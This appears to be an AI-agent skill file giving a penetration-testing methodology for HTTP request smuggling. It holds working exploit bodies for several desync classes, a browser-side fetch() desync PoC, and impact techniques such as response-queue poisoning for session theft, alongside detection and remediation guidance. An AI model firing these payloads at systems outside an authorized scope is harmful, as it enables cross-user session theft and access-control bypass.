---
name: godmode-request-smuggling
description: "HTTP request smuggling / desync for authorized web testing: detect and exploit CL.TE, TE.CL, TE.TE, and the modern CL.0 / 0.CL / H2.CL / H2.TE classes, plus HTTP/2-to-HTTP/1.1 downgrade desync, HTTP/2 CRLF/header injection, client-side (browser-powered) desync, Expect-header desync, early-response gadgets (Kettle 2025) and the 2026 triggers (duplicate Content-Length, request-side multipart/byteranges, dangling-byte queue poisoning, Nginx $uri CRLF desync). Covers timing and differential detection, response-queue poisoning, tunnelling, front-end auth bypass, cache poisoning via desync, and HTTP Request Smuggler / Turbo Intruder. Companion arsenal.md and bypasses.md. Load when a target sits behind a reverse proxy, CDN, or load balancer and you want to test for desync, or when triaging odd 4xx/timeouts, cross-user response bleed, or front-end/back-end header disagreement."
version: "1.2.0"
last_verified: "2026-12-31"
category: web
surface: "Web application behind a chain of HTTP proxies / CDN / load balancer"
severity: critical
difficulty: advanced
triggers:
  - "request smuggling"
  - "http desync"
  - "cl.te"
  - "te.cl"
  - "h2.cl"
  - "h2.te"
  - "client-side desync"
  - "http/2 downgrade smuggling"
  - "response queue poisoning"
  - "crlf desync"
  - "0.cl"
  - "cl.0"
tags:
  - request-smuggling
  - desync
  - http2
  - web
  - proxy
mitre:
  - T1190
  - T1557
cwe:
  - CWE-444
  - CWE-436
owasp:
  - "A04:2021"
  - "A06:2025"
  - "WSTG-INPV-15"
capec:
  - CAPEC-33
  - CAPEC-105
tools:
  - burp-suite
  - http-request-smuggler
  - turbo-intruder
  - smuggler-py
  - h2csmuggler
  - param-miner
  - crlf-powered-desync-scanner
prerequisites:
  - godmode-rules-of-engagement
related:
  - godmode-web-cache-poisoning
  - godmode-waf-bypass
  - godmode-xss
  - godmode-ssrf
  - godmode-crlf-injection
  - godmode-edge-misconfiguration
authorization: required
sources:
  - title: "PortSwigger — HTTP request smuggling (Web Security Academy)"
    url: "https://portswigger.net/web-security/request-smuggling"
    kind: docs
  - title: "PortSwigger Research — HTTP Desync Attacks: Request Smuggling Reborn"
    url: "https://portswigger.net/research/http-desync-attacks-request-smuggling-reborn"
    date: "2019-08"
    kind: research
  - title: "PortSwigger Research — HTTP/2: The Sequel is Always Worse"
    url: "https://portswigger.net/research/http2"
    date: "2021-08"
    kind: research
  - title: "PortSwigger Research — Browser-Powered Desync Attacks"
    url: "https://portswigger.net/research/browser-powered-desync-attacks"
    date: "2022-08"
    kind: research
  - title: "PortSwigger Research — HTTP/1.1 must die: the desync endgame"
    url: "https://portswigger.net/research/http1-must-die"
    date: "2025-08-06"
    kind: research
  - title: "OWASP WSTG v4.2 — WSTG-INPV-15 Testing for HTTP Splitting Smuggling"
    url: "https://owasp.org/www-project-web-security-testing-guide/v42/4-Web_Application_Security_Testing/07-Input_Validation_Testing/15-Testing_for_HTTP_Splitting_Smuggling"
    kind: standard
  - title: "Burp HTTP Request Smuggler (BApp / GitHub)"
    url: "https://github.com/PortSwigger/http-request-smuggler"
    kind: tool
  - title: "HackTricks — HTTP Request Smuggling / HTTP Desync Attack"
    url: "https://book.hacktricks.xyz/pentesting-web/http-request-smuggling"
    kind: research
  - title: "Akamai — CVE-2025-32094 HTTP request smuggling (folded Expect + OPTIONS-with-body)"
    url: "https://www.akamai.com/blog/security/cve-2025-32094-http-request-smuggling"
    date: "2025-08"
    kind: advisory
  - title: "NVD — CVE-2025-32094 (Akamai, HTTP request smuggling, CWE-444)"
    url: "https://nvd.nist.gov/vuln/detail/CVE-2025-32094"
    date: "2025-08-07"
    kind: cve
  - title: "PortSwigger blog (guest post, Julen Garrido Estévez) — HTTP/1.1 Must Die: Conquering the 0.CL Challenge (lab walkthrough)"
    url: "https://portswigger.net/blog/http-1-1-must-die-conquering-the-0-cl-challenge"
    date: "2026-03-13"
    kind: research
  - title: "http1mustdie.com — summary and FAQ for the 2025 desync research"
    url: "https://http1mustdie.com/"
    date: "2025-08"
    kind: docs
  - title: "PortSwigger Research (James Kettle) — Can AI do novel security research? Meet the HTTP Terminator"
    url: "https://portswigger.net/research/can-ai-do-novel-security-research"
    date: "2026-08-05"
    kind: research
  - title: "PortSwigger Research (Tom Stacey, Tobia Righi) — CRLF-powered desync attacks"
    url: "https://portswigger.net/research/crlf-powered-desync-attacks"
    date: "2026-08-05"
    kind: research
  - title: "crlf-powered-desync-scanner (Burp extension, Tom Stacey)"
    url: "https://github.com/t0xodile/crlf-powered-desync-scanner"
    date: "2026-08"
    kind: tool
---

# HTTP Request Smuggling / Desync — Offensive Testing Methodology

Request smuggling exploits a disagreement between two HTTP servers in a chain (CDN/proxy/load balancer in front, origin behind) about where one request ends and the next begins. Get them to disagree and you can prepend attacker-controlled bytes onto the *next visitor's* request — stealing their session, bypassing front-end access control, poisoning the shared cache, or tunnelling past the WAF. The classic header-based variants are mostly patched on modern stacks; the live money is in HTTP/2 downgrade desync and the CL.0 / 0.CL / client-side families.

> **Authorization:** Desync is inherently cross-user — a successful attack can corrupt requests belonging to *real users* of the target. Only test within a written, authorized scope, prefer the safe self-poisoning PoCs below, and never leave a persistent desync primitive running against shared infrastructure. Coordinate timing windows with the client. See `godmode-rules-of-engagement`.

## Quick Workflow

1. **Map the chain.** Confirm there is a front-end *and* a separate back-end (CDN headers, `Via`, `X-Cache`, differing error pages, `Server` mismatches). No proxy chain → no smuggling.
2. **Pick the protocol surface.** Does the front-end speak HTTP/2 to you but downgrade to HTTP/1.1 upstream? That is the richest modern vector (H2.CL/H2.TE/CRLF).
3. **Probe safely with timing**, then confirm with a differential (self-contained) proof that does not touch other users.
4. **Classify the desync** (CL.TE / TE.CL / TE.TE / CL.0 / 0.CL / H2.*).
5. **Choose an impact primitive:** front-end auth bypass, response-queue poisoning, request tunnelling (header capture), web cache poisoning, or victim-browser (client-side) desync.
6. **Prove impact with a self-targeted PoC**, document the exact bytes, then advise remediation (`godmode-reporting`).

---

## Reconnaissance & Surface Mapping

```bash
# Is there a proxy chain at all? Look for intermediary fingerprints.
curl -sI https://target.example/ | grep -iE 'via|x-cache|cf-ray|x-served-by|age|server|x-amz-cf'
# Does the edge speak HTTP/2 to clients? (downgrade desync lives here)
curl -sI --http2 https://target.example/ -o /dev/null -w '%{http_version}\n'
# Compare front-end vs back-end behaviour: an invalid Host or a back-end-only path
#   often produces a visibly different error page from the two tiers.
```

Key questions before firing anything:
- **Two tiers?** If one server handles everything, there is nothing to desync.
- **Does the back-end reuse the TCP connection** between requests? Desync depends on connection reuse/keep-alive to the origin.
- **HTTP/1 or HTTP/2 upstream?** HTTP/2 end-to-end (no downgrade) is largely immune; a downgrade re-introduces the whole attack class.

---

## Detection & Triage

Automate first with the Burp **HTTP Request Smuggler** extension (`Smuggle probe` → it runs the timing permutations, HTTP/2 downgrade probes, and reports likely class). Then confirm by hand. Decision rule: **timing to find it, differential to prove it, never a live-user payload to "confirm."**

### Timing detection (low-risk discovery)

**CL.TE** — front-end honours `Content-Length`, back-end honours `Transfer-Encoding`. A hang means the back-end is waiting for a chunk that never arrives:

```http
POST / HTTP/1.1
Host: target.example
Transfer-Encoding: chunked
Content-Length: 4

1
A
X
```

> Front-end forwards only `1\r\nA` (CL=4). Back-end reads chunk `A`, then waits for the next chunk terminator → **~socket-timeout delay = CL.TE**.

**TE.CL** — front-end honours `Transfer-Encoding`, back-end honours `Content-Length`. Timing here can wedge the socket, so prefer HTTP Request Smuggler's differential probe; if you must time it manually, use a short, self-contained body and be ready for a dropped connection.

Repeat every timing test 3× against a 0-delay baseline. Network jitter produces false positives.

### Differential / connection-state confirmation (the honest proof)

The safest confirmation is **self-contained**: smuggle a request that breaks *your own* next request on the same connection (a "connection-locked" / HEAD-based or 404-differential proof) rather than poisoning a stranger. HTTP Request Smuggler's "confirmation" mode and `turbo intruder` do this by sending a smuggle request immediately followed by a normal request on the same socket and watching the second response change (e.g. a 404 for a path you never requested).

```
# Decision tree from observed behaviour
Timeout on CL.TE probe .............. likely CL.TE  -> try the CL.TE exploit body
Timeout on TE.CL probe .............. likely TE.CL  -> try the TE.CL exploit body
Second (normal) response is 404/odd . desync confirmed on this connection
Only works via HTTP/2 client ........ downgrade desync (H2.CL / H2.TE / H2 CRLF)
No header desync but body "leaks" ... CL.0 / 0.CL (endpoint ignores body length)
```

---

## Exploitation

All bodies below use `\r\n` line endings. In Burp Repeater disable "Update Content-Length" so you control the exact bytes, and send over a single connection. Every `Content-Length` and chunk size below was computed for the exact bytes shown (CRLF = 2 bytes, no trailing CRLF unless a blank line is shown). If you change a host name or a header, recompute:

```bash
# prints decimal length (Content-Length) and hex length (chunk size); write \r\n literally
cl(){ python3 -c 'import sys,codecs; b=codecs.escape_decode(sys.argv[1])[0]; print(len(b), format(len(b),"x"))' "$1"; }
cl '0\r\n\r\nGET /admin HTTP/1.1\r\nX: X'      # -> 30 1e
```

### CL.TE (front-end CL, back-end TE)

```http
POST / HTTP/1.1
Host: target.example
Content-Length: 30
Transfer-Encoding: chunked

0

GET /admin HTTP/1.1
X: X
```

> Body = `0\r\n\r\nGET /admin HTTP/1.1\r\nX: X` = 30 bytes. Front-end (CL=30) forwards the whole body. Back-end (TE) stops at `0\r\n\r\n`; the leftover `GET /admin...` becomes the prefix of the **next** request on that connection.

### TE.CL (front-end TE, back-end CL)

```http
POST / HTTP/1.1
Host: target.example
Content-Length: 4
Transfer-Encoding: chunked

41
GPOST / HTTP/1.1
Host: target.example
Content-Length: 15

x=1
0

```

> The chunk data runs from `GPOST` to `x=1` = 65 bytes = hex `41`, followed by `\r\n0\r\n\r\n`. Front-end (TE) reads that chunk and the `0` terminator. Back-end (CL=4) consumes only `41\r\n`, leaving the smuggled `GPOST ...` request queued. The inner `Content-Length: 15` is deliberately larger than `x=1` so the back-end absorbs the start of the next request into that body. A two-digit hex size keeps the outer CL at 4; with a one- or three-digit size, change the outer CL to match.

### TE.TE (both support TE — obfuscate so one tier ignores it)

```http
Transfer-Encoding: chunked
Transfer-Encoding: x            # dupe header, one tier takes the last
Transfer-Encoding:[tab]chunked  # leading tab
 Transfer-Encoding: chunked     # leading space (folded)
Transfer-Encoding
 : chunked                      # header-name split
X: X[\n]Transfer-Encoding: chunked
```

> Find an obfuscation one tier accepts and the other rejects → collapses TE.TE into CL.TE or TE.CL.

### HTTP/2 downgrade desync (H2.CL / H2.TE) — the modern primary vector

When the edge speaks HTTP/2 to you but HTTP/1.1 upstream, it *rewrites* your request. HTTP/2 has its own length, so an injected `content-length`/`transfer-encoding` header is ignored by the edge but honoured by the downgraded back-end request.

```
# H2.TE — inject transfer-encoding (send as a real HTTP/2 request, e.g. Burp Repeater in HTTP/2 mode)
:method   POST
:path     /
:authority target.example
transfer-encoding: chunked

0

SMUGGLED-PREFIX...
```

```
# H2.CL — declare a short content-length; edge ignores it, back-end truncates on it
:method   POST
:path     /
:authority target.example
content-length: 0

GET /admin HTTP/1.1
X: X
```

**HTTP/2 CRLF / header injection:** many HTTP/2 stacks fail to strip `\r\n` inside header *values* or *names* when downgrading, letting you inject whole headers or a request line:

```
foo: bar\r\nTransfer-Encoding: chunked     # value with embedded CRLF
```

### CL.0 and 0.CL (2025 "desync endgame")

Some back-end endpoints ignore the body entirely on certain routes (static files, redirects, some error paths) — effectively `Content-Length: 0` from their point of view. If the front-end still forwards the body, it becomes the next request (**CL.0**). The inverse (front-end treats as 0, back-end reads CL) is **0.CL**. Enumerate endpoints that are likely to ignore the body (GET-style handlers, redirects, `OPTIONS`) and test each:

```http
POST /static/style.css HTTP/1.1
Host: target.example
Content-Length: 29
Connection: keep-alive

GET /admin HTTP/1.1
Foo: bar
```

### Client-side desync (browser-powered)

A CL.0-style desync on an endpoint reachable cross-origin can be triggered **from a victim's browser** via `fetch()`, with no attacker-in-the-middle. The browser reuses the connection; the smuggled prefix hits the victim's next same-origin request.

```js
// PoC concept — runs on an attacker page, abuses the victim's own connection pool.
fetch('https://target.example/vuln-endpoint', {
  method: 'POST',
  body: 'GET /some-reflecting-path HTTP/1.1\r\nFoo: bar',
  mode: 'no-cors', credentials: 'include',
}).then(() => location = 'https://target.example/');
```

### Impact primitives (pick per scope)

- **Front-end auth bypass:** smuggle `GET /admin` so the back-end serves a route the front-end would have blocked.
- **Response-queue poisoning:** desync so responses shift by one — the next user gets *your* response and you get *theirs* (captures their session cookie/CSRF token). High impact, cross-user: use only with explicit approval and a controlled window.
- **Request tunnelling / header capture:** smuggle a request whose body reflects captured headers (e.g. into a search field) to steal `Cookie`/`Authorization` from the victim's request.
- **Cache poisoning via desync:** combine with `godmode-web-cache-poisoning` to persist an injected response.

---

## Payload Arsenal

The exploit bodies above cover the primary vectors inline. The **exhaustive set** — every detection probe and exploit body per class (CL.TE, TE.CL, TE.TE obfuscations, H2.CL, H2.TE, H2 CRLF, CL.0, 0.CL, Expect-based CL.0 + obfuscated variant, early-response gadgets, client-side `fetch` PoCs) with the exact bytes and the response that confirms each — is in [`arsenal.md`](arsenal.md). Disable "Update Content-Length" in Burp and send over one connection. Authorized scope; self-targeted PoCs only.

### Detection probe quick-reference (safe, timing/differential)

```text
CL.TE   : TE:chunked + CL:4, body "1\r\nA\r\nX"           -> hang = back-end waits for chunk
TE.CL   : TE:chunked + CL:6, body "0\r\n\r\nX" (6 bytes)  -> hang = back-end waits for the 6th byte; prefer the diff probe (socket wedge risk)
CL.0    : POST a body-ignoring route (static/redirect/OPTIONS), CL>0 -> smuggled line hits next req
0.CL    : needs an EARLY-RESPONSE GADGET (route that replies before reading body) -> then confirm as CL.0
H2.*    : send real HTTP/2, inject transfer-encoding / content-length / CRLF in a header value
Expect  : Expect: 100-continue (folded/obfuscated) to split framing (CVE-2025-32094 class)
```

### Expect-based desync (2025 — Kettle "desync endgame" / Akamai CVE-2025-32094 class)

```http
POST / HTTP/1.1
Host: target.example
Content-Length: 45
Expect: 100-continue

GET /admin HTTP/1.1
Host: target.example

```

> Body = `GET /admin HTTP/1.1\r\nHost: target.example\r\n\r\n` = 45 bytes (the blank line is part of it).

> A front-end that mishandles `Expect: 100-continue` (especially folded/obfuscated, e.g. a leading space or duplicate) can desync against a back-end that ignores or honours it differently — the Akamai case (CVE record: an HTTP/1.x `OPTIONS` request with `Expect: 100-continue` using obsolete line folding made two in-path Akamai servers disagree) let a second request ride in the body. Try obfuscated forms: `Expect:[tab]100-continue`, duplicate `Expect`, `Expect: y 100-continue`.

### Early-response gadget (unlocks 0.CL)

```text
Find a route that responds BEFORE consuming the body: large static file, a redirect (301/302),
an error (400/404/405), or reserved Windows/IIS device names (con, nul, aux, ...) that trigger
an instant response. The premature response desyncs the socket -> convert 0.CL to CL.0 to confirm.
```

### 2026 desync research (HTTP Terminator, CRLF-powered desync)

Two PortSwigger papers from Black Hat USA 2026 (both 2026-08-05) extend the trigger set. Treat each as a probe to add to your checklist, not a guaranteed class; detail and probe bytes are in [arsenal](arsenal.md) section 14.

**James Kettle, "Meet the HTTP Terminator"** (an autonomous system that generated and tested desync hypotheses against in-scope bug bounty targets; source at `github.com/portswigger/http-terminator`):
- **Duplicate matching `Content-Length`** — two identical, valid `Content-Length` headers made some servers treat the body as length 0 (CL.0). Hits included a bank, where the bank attributed it to a Citrix NetScaler misconfiguration. Tell: a clean, single RFC-valid request that comes back with **two** responses.
- **`Content-Type: multipart/byteranges` on a request** — a response-only rule (RFC 2616 §19.2) applied to requests became a CL.0 trigger on several server implementations.
- **HTTP/1.0 + `Transfer-Encoding`** (`chunked`, and also `gzip`) as a CL.0 trigger; one case traced to F5 BIG-IP.
- **Shared-parser confusion** — the general lesson behind the two above: a parser that shares code between requests and responses may apply response semantics to requests, so try response-only headers and framing rules in requests.
- **Status-line injection** — some servers copy the request's protocol token into the response status line; a malformed token (the paper uses `COW<`) can break front-end response buffering. Impact was still hypothetical in the paper.
- **Range cache poisoning** — a multi-range `Range` request answered with `200` instead of `206` may be cached as the full object; a research lead, see `godmode-web-cache-poisoning`.
- **Dangling-byte response-queue poisoning** — leave the smuggled request one byte short so the back-end only answers it once the next (victim) request arrives, which removes the race. This is cross-user by design: never use it outside an explicitly approved window.
- **Detection primitive** — the paper's harness sent a baseline `GET /`, then the trigger on a separate connection, and flagged a changed baseline as cross-request contamination. That check touches the shared pool, so on production prefer the same-connection self-test and keep volume low.
- **Tooling** — HTTP Request Smuggler gained the most effective new vectors and a request-contamination check; Turbo Intruder gained an MCP interface; Param Miner gained a "protocol ruler" (back-end header-length limit used to measure front-end header rewriting). All via the BApp store.

**Tom Stacey and Tobia Righi, "CRLF-powered desync attacks":** Nginx `proxy_pass http://backend$uri;` uses the normalised `$uri`, which URL-decodes `%0d%0a`, so CRLF in the path injects lines into the upstream request; `return 302 https://example.com$uri;` gives response header injection. OpenResty and Tengine inherit the same patterns. From one injected header the paper builds CL.TE (inject `Transfer-Encoding: chunked`), request splitting and response-queue poisoning (double CRLF), 0.CL, browser-powered variants and response-header injection. Safe status-code probes (inject into the path, keep the trailing ` HTTP/1.1` absorbed by a dummy header):

```text
GET /%20HTTP/1.1%0d%0aTransfer-Encoding:%20x%0d%0aFoo:%20bar HTTP/1.1   -> 501 Not Implemented = injected header reached upstream
GET /%20HTTP/1.1%0d%0aExpect:%20asdf%0d%0aX:%20x HTTP/1.1               -> 417 Expectation Failed
GET /%20HTTP/13.37%0d%0aFoo:%20bar HTTP/1.1                            -> 505 = upstream parsed the injected request line
```

Tools: Burp extension `t0xodile/crlf-powered-desync-scanner`; nuclei templates and labs at `turtlesec-software/crlf-desyncs`. For CRLF injection outside the proxy path see `godmode-crlf-injection`.

---

## Current Techniques & Recent CVEs

Keep this dated and sourced; verify any CVE/version against the vendor advisory before reporting.

| Date | Technique / research | Applies to | Notes / Source |
|---|---|---|---|
| 2025-08 | **CVE-2025-32094** — Expect-header request smuggling: an HTTP/1.x `OPTIONS` request with `Expect: 100-continue` and obsolete line folding made two in-path Akamai servers disagree | Akamai Ghost edge (pre-2025-03-26; platform-fixed) | Akamai advisory + NVD (CWE-444); reported via bug bounty Mar 2025, no evidence of exploitation |
| 2026-08 | **CRLF-powered desync** — Nginx `proxy_pass ...$uri` decodes `%0d%0a` into the upstream request: header injection, CL.TE, request splitting, RQP | Nginx, OpenResty, Tengine configs using `$uri` / `$document_uri` | Stacey and Righi, PortSwigger Research 2026-08-05; scanner `t0xodile/crlf-powered-desync-scanner` |
| 2026-08 | **HTTP Terminator findings** — duplicate matching `Content-Length` and request-side `multipart/byteranges` as CL.0 triggers, HTTP/1.0 + TE, status-line injection, range cache poisoning lead, dangling-byte RQP | HTTP/1.1 upstream; named cases include a Citrix NetScaler misconfiguration and F5 BIG-IP | Kettle, PortSwigger Research 2026-08-05; HTTP Request Smuggler / Turbo Intruder / Param Miner updates |
| 2025-08 | **0.CL via early-response gadgets** — 0.CL (long thought unexploitable) becomes viable when a route replies before reading the body (IIS `/con`, server-level redirects); a double-desync converts it to CL.0 | HTTP/1.1 upstream behind CDNs | Kettle, "HTTP/1.1 must die" (2025-08-06); lab walkthrough: PortSwigger blog "Conquering the 0.CL Challenge" (2026-03-13) |
| 2025-08 | **CL.0 / 0.CL / Expect-based desync + "visible" desync probes** — HTTP/1.1 Must Die: the desync endgame; mass-affected CDNs (Akamai, Netlify) and apps (T-Mobile, GitLab in the disclosure history) | HTTP/1.1 upstream behind CDNs; many vendors | Expands taxonomy beyond CL/TE; V-H/H-V discrepancy probes + HTTP Request Smuggler v3.0 (PortSwigger / Black Hat USA 2025) |
| 2022-08 | **Browser-powered / client-side desync** (CL.0, victim-triggered via `fetch`) | Endpoints that ignore request body, reachable cross-origin | No MITM needed; weaponizes the victim's own browser connection pool |
| 2021-08 | **HTTP/2 downgrade desync (H2.CL/H2.TE), HTTP/2 CRLF/header injection, request splitting/tunnelling** | Edges that downgrade HTTP/2 → HTTP/1.1 upstream | Still the most productive class on modern CDNs ("HTTP/2: The Sequel is Always Worse") |
| 2019-08 | **CL.TE / TE.CL / TE.TE timing + differential methodology** | HTTP/1.1 proxy chains | The canonical foundation ("Request Smuggling Reborn") |

End-to-end HTTP/2 (no downgrade) neutralizes most of this — the single best remediation is to stop downgrading. Kettle's 2026 paper restates it as "never use upstream HTTP/1.1".

---

## WAF / Filter / Defense Bypass

Desync is itself a premier WAF bypass: the front-end WAF inspects the *visible* request while the smuggled prefix slips to the back-end un-inspected (request tunnelling). HTTP/2 header injection also sidesteps HTTP/1-oriented signature rules. The **full TE.TE obfuscation set, HTTP/2 CRLF-injection variants, and chunk-extension / line-folding tricks** that collapse a hardened stack into an exploitable one are in [`bypasses.md`](bypasses.md). See `godmode-waf-bypass` for header-mutation and chunked-encoding tricks that pair with TE.TE obfuscation.

---

## Proving Impact (Safe PoC)

- **Self-poison, not cross-user.** The report-grade proof is a *connection-locked* or self-targeted desync: smuggle a prefix that makes **your own** immediate follow-up request return something it provably shouldn't (a 404 for an unrequested path, a 405, or reflected marker). This demonstrates the primitive without touching real users.
- For auth-bypass, show the back-end serving a restricted path's response to a smuggled line — capture the request/response pair with timestamps.
- **Do not** run sustained response-queue poisoning on shared production infra to "prove" session theft; describe the escalation and demonstrate it only in a client-provided window or a staging mirror.
- Always include the exact byte sequence (hexdump) so the fix can be verified.

---

## Detection / Defender View

- **In logs:** requests whose method/path on the back-end do not match anything the front-end logged (smuggled lines appear only in origin logs); malformed/duplicate `Transfer-Encoding`/`Content-Length`; chunked bodies with non-standard framing; spikes in back-end socket timeouts; one client's response served to another (support tickets about "I saw someone else's data").
- **Signatures/telemetry:** alert on requests containing both `Content-Length` and `Transfer-Encoding`; on obfuscated TE headers (leading whitespace, duplicate, split); on CRLF bytes inside HTTP/2 header values post-downgrade; correlate front-end and back-end request IDs and flag mismatches.
- **2026 patterns:** two `Content-Length` headers (even identical), `Content-Type: multipart/byteranges` on a request, HTTP/1.0 requests carrying `Transfer-Encoding`, bodies on GET/HEAD/OPTIONS, `%0d%0a` or `%0a` in request paths at an Nginx/OpenResty/Tengine tier, and a status line that echoes an odd protocol token.
- **Hunt:** unexplained cross-user data exposure, cache entries whose content doesn't match their key, and periodic latency cliffs on keep-alive connections.

## Remediation

- **Use HTTP/2 end-to-end** (no HTTP/1.1 downgrade to the origin) — this eliminates the downgrade class outright. Where downgrade is unavoidable, normalize and re-validate framing on the way down.
- **Reject ambiguous framing:** a request with both `Content-Length` and `Transfer-Encoding`, with duplicate/obfuscated `Transfer-Encoding`, or with invalid chunk encoding must be rejected (not "best-effort parsed") by every tier.
- **Make the front-end and back-end parse identically** (same server software/config, or a normalizing proxy). Disable back-end TCP connection reuse for upstreams you don't fully control if you cannot guarantee identical parsing.
- **Strip CRLF** from HTTP/2 header names/values before downgrading; reject requests that contain them.
- **Validate the request body is actually consumed** on endpoints that "ignore" it (close CL.0/0.CL gaps).
- Where HTTP/1.1 upstream must stay: apply a **method allow-list on both tiers** and allow bodies only on POST (and PUT/PATCH if needed); reject bodies on GET, HEAD and OPTIONS (Kettle 2026). Reject duplicate `Content-Length` headers even when they match.
- **Nginx / OpenResty / Tengine:** do not build `proxy_pass` or `return` targets from `$uri` or `$document_uri`, and do not use regex captures that allow whitespace or CR/LF in those directives (Stacey and Righi 2026).

## Engagement Cheatsheet

```bash
# 1. confirm a proxy chain + HTTP/2 edge
curl -sI --http2 https://target.example/ -o /dev/null -w 'ver=%{http_version}\n'
# 2. automated discovery (Burp): Extensions -> HTTP Request Smuggler -> Smuggle probe
#    then run "confirmation" (connection-locked / differential) mode
# 3. manual timing: CL.TE body (hang = positive), repeat 3x vs 0-delay baseline
# 4. HTTP/2 downgrade: Repeater in HTTP/2 mode, inject transfer-encoding / content-length / CRLF
# 4b. 2026 triggers: duplicate identical Content-Length, request-side multipart/byteranges, HTTP/1.0 + TE;
#     Nginx $uri CRLF probes (501 / 417 / 505 status tells) or the crlf-powered-desync-scanner extension
# 5. prove with a SELF-targeted 404-differential; capture exact bytes (hexdump); recompute CL with cl()
# 6. report: class, exact bytes, impact primitive, "use HTTP/2 e2e + reject ambiguous framing"
```

## Pitfalls & OPSEC

- **Content-Length auto-recalculation** in tools silently breaks every payload — turn it off in Burp Repeater.
- Timing tests on **TE.CL can wedge the socket**; prefer differential confirmation.
- Desync is **cross-user by nature** — a careless live payload can corrupt real traffic and even persist via cache. Self-target your PoCs.
- Load balancers may route your follow-up request to a **different back-end**, dropping the desync — pin the connection (keep-alive) and retry.
- HTTP/2 attacks require a client that sends *raw* HTTP/2 (Burp, `h2csmuggler`, `turbo intruder`) — `curl` normalizes too much.
- Expect subtle, intermittent results; connection pools and keep-alive timeouts make desync flaky. Re-confirm before reporting.

## Key References

- CWE-444 (HTTP request/response smuggling), CWE-436 (interpretation conflict); OWASP A04:2021 / A06:2025 (Insecure Design, per the CWE-444 membership list); WSTG-INPV-15 (v4.2, HTTP Splitting Smuggling); CAPEC-33, CAPEC-105 (request splitting); ATT&CK T1190, T1557.
- PortSwigger — HTTP request smuggling (Academy) — https://portswigger.net/web-security/request-smuggling
- PortSwigger Research — Request Smuggling Reborn (2019) — https://portswigger.net/research/http-desync-attacks-request-smuggling-reborn
- PortSwigger Research — HTTP/2: The Sequel is Always Worse (2021) — https://portswigger.net/research/http2
- PortSwigger Research — Browser-Powered Desync Attacks (2022) — https://portswigger.net/research/browser-powered-desync-attacks
- PortSwigger Research — HTTP/1.1 must die: the desync endgame (2025) — https://portswigger.net/research/http1-must-die
- PortSwigger Research — Can AI do novel security research? Meet the HTTP Terminator (2026-08-05) — https://portswigger.net/research/can-ai-do-novel-security-research
- PortSwigger Research — CRLF-powered desync attacks (2026-08-05) — https://portswigger.net/research/crlf-powered-desync-attacks
- PortSwigger blog — HTTP/1.1 Must Die: Conquering the 0.CL Challenge (2026-03-13) — https://portswigger.net/blog/http-1-1-must-die-conquering-the-0-cl-challenge
- Akamai — CVE-2025-32094 (2025-08) — https://www.akamai.com/blog/security/cve-2025-32094-http-request-smuggling
- Burp HTTP Request Smuggler — https://github.com/PortSwigger/http-request-smuggler
- crlf-powered-desync-scanner — https://github.com/t0xodile/crlf-powered-desync-scanner
- OWASP WSTG-INPV-15 (v4.2) — https://owasp.org/www-project-web-security-testing-guide/v42/4-Web_Application_Security_Testing/07-Input_Validation_Testing/15-Testing_for_HTTP_Splitting_Smuggling
